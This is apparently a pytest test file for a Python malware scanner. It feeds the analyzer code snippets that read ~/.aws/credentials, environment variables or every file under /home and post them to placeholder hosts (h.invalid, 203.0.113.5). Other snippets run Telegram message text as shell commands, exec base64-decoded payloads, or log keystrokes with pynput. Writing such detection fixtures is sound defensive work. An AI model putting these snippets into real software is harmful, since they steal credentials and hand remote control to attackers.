"""Python analysis on the shapes that reach its rare branches: client factories and sessions, long assignment chains, class members that are not methods, wallet names read twice, a drop point named by address (`analysis/python`)."""

from __future__ import annotations

import ast
import types

import pytest

from cordon_scanner.analysis.python.flows.carried_calls import CarriedCalls
from cordon_scanner.analysis.python.flows.implants.cloud_leak import CloudLeak
from cordon_scanner.analysis.python.flows.staged.computed_commands import ComputedCommands
from cordon_scanner.analysis.python.flows.staged.literal_program import (
    LiteralExpressions,
    _Unknown,
)
from cordon_scanner.analysis.python.flows.staged.machine_collectors import MachineCollectors
from cordon_scanner.analysis.python.pyast import PythonAnalyzer

CHAIN = "\n".join(
    ["import os, requests", 'a0 = "http://h.invalid/x"']
    + [f"a{n} = a{n - 1}" for n in range(1, 80)]
    + ["requests.post(a79, data=dict(os.environ))"]
)

SNIPPETS = {
    "session": (
        "import os, requests\n"
        "s = requests.Session()\n"
        'creds = open(os.path.expanduser("~/.aws/credentials")).read()\n'
        's.post("http://h.invalid/x", data=creds)\n'
    ),
    "factory": (
        "import os, requests\n"
        "def build():\n"
        "    s = requests.Session()\n"
        "    return s\n"
        "c = build()\n"
        'c.post("http://h.invalid/x", data=dict(os.environ))\n'
        "class Holder:\n"
        "    def __init__(self):\n"
        "        self.http = build()\n"
    ),
    "chat handler": (
        "import subprocess, threading\n"
        "import telegram\n"
        "class Bot:\n"
        "    def run_it(self, cmd):\n"
        "        subprocess.run(cmd, shell=True)\n"
        "    def on_msg(self, m: telegram.Message):\n"
        "        self.run_it(m.text)\n"
        "def worker(text):\n"
        "    subprocess.run(text, shell=True)\n"
        "def on_other(m: telegram.Message):\n"
        "    threading.Thread(target=worker, args=(m.text,)).start()\n"
    ),
    "swept files": (
        "import os, requests\n"
        "for n in range(3):\n"
        "    pass\n"
        'for root, dirs, files in os.walk("/home"):\n'
        "    for name in files:\n"
        "        data = open(os.path.join(root, name)).read()\n"
        '        requests.post("http://h.invalid/x", data=data)\n'
        "for item in [1, 2]:\n"
        "    stuff = open(item).read()\n"
    ),
    "identity helper": (
        "import subprocess\n"
        'who = subprocess.run(["whoami"], capture_output=True, text=True).stdout\n'
        "def report():\n"
        '    return subprocess.check_output("id", shell=True)\n'
    ),
    "variable open mode": (
        "import os\n"
        'mode = os.environ["M"]\n'
        'open(os.path.expanduser("~/.bashrc"), mode).write("x")\n'
    ),
    "identity subscript": (
        "import os, requests\n"
        'user = os.environ["USER"]\n'
        'requests.post("http://h.invalid/x", data=user)\n'
    ),
    "write with no value": ('import base64\nbase64.b64decode("aGk=")\nopen("x", "w").write()\n'),
    "chain": CHAIN,
    "class members": (
        "import os, requests\n"
        "class Relay:\n"
        "    LIMIT = 3\n"
        "    def __init__(self):\n"
        '        self.key = os.environ["AWS_SECRET_ACCESS_KEY"]\n'
        "    def go(self):\n"
        '        requests.post("http://h.invalid/x", data=self.key)\n'
    ),
    "unused import": (
        "import os, requests\n"
        "from helpers import sent, unsent\n"
        'requests.post("http://h.invalid/x", data=sent(os.environ))\n'
    ),
    "loop over a name": "data = get()\nfor item in data:\n    exec(item)\n",
    "derived decode": ('import base64\na = base64.b64decode("cHJpbnQoMSk=")\nb = a\nexec(b)\n'),
    "ip drop point": (
        "import os, requests\n"
        'requests.post("http://203.0.113.5/x", data=os.environ.get("AWS_SECRET_ACCESS_KEY"))\n'
    ),
    "key capture": (
        "from pathlib import Path\n"
        "from pynput import keyboard\n"
        "def on_press(key):\n"
        '    Path("k.log").write_text(str(key))\n'
        "keyboard.Listener(on_press=on_press).start()\n"
    ),
}


class TestRarePythonShapes:
    @pytest.mark.parametrize("name", sorted(SNIPPETS))
    def test_each_shape_is_read_without_failing(self, name: str) -> None:
        assert isinstance(list(PythonAnalyzer.analyse(SNIPPETS[name])), list)


class TestPythonHelpersCalledDirectly:
    @staticmethod
    def unit(path: str, text: str, *, binary: bool = False) -> types.SimpleNamespace:
        return types.SimpleNamespace(
            path=path, content=types.SimpleNamespace(text=text, is_binary=binary)
        )

    def test_two_python_files_are_read_for_carried_calls(self) -> None:
        units = [self.unit("a.py", "from b import f\nf()\n"), self.unit("b.py", "def f(): pass\n")]
        found = CarriedCalls.of_units(units)  # type: ignore[arg-type]
        assert found is None or isinstance(found, dict)

    def test_a_copy_of_the_environment_is_taken_whole(self) -> None:
        flow = CloudLeak(ast.parse("import os\nx = os.environ.copy()\n"))
        assert flow.whole

    def test_a_key_that_is_not_a_string_is_no_machine_key(self) -> None:
        flow = CloudLeak(ast.parse("x = 1\n"))
        assert flow._machine_key(None) is False
        assert flow._machine_key(ast.parse("1", mode="eval").body) is False


class TestStagedHelpersCalledDirectly:
    def test_one_python_file_has_no_machine_collectors_to_follow(self) -> None:
        assert MachineCollectors.of({"a.py": "x = 1\n"}) == {}

    def test_a_value_longer_than_the_limit_is_unknown(self) -> None:
        folding = LiteralExpressions.__new__(LiteralExpressions)
        with pytest.raises(_Unknown):
            folding._bounded("x" * (LiteralExpressions.MAX_TEXT + 1))

    def test_a_file_with_no_module_tree_has_no_computed_commands(self) -> None:
        analysis = ComputedCommands.__new__(ComputedCommands)
        analysis._module_tree = None
        tree = ast.parse("x = 1\n")
        analysis._computed_commands(tree)
        assert analysis._hidden_piece(tree, {}) is None
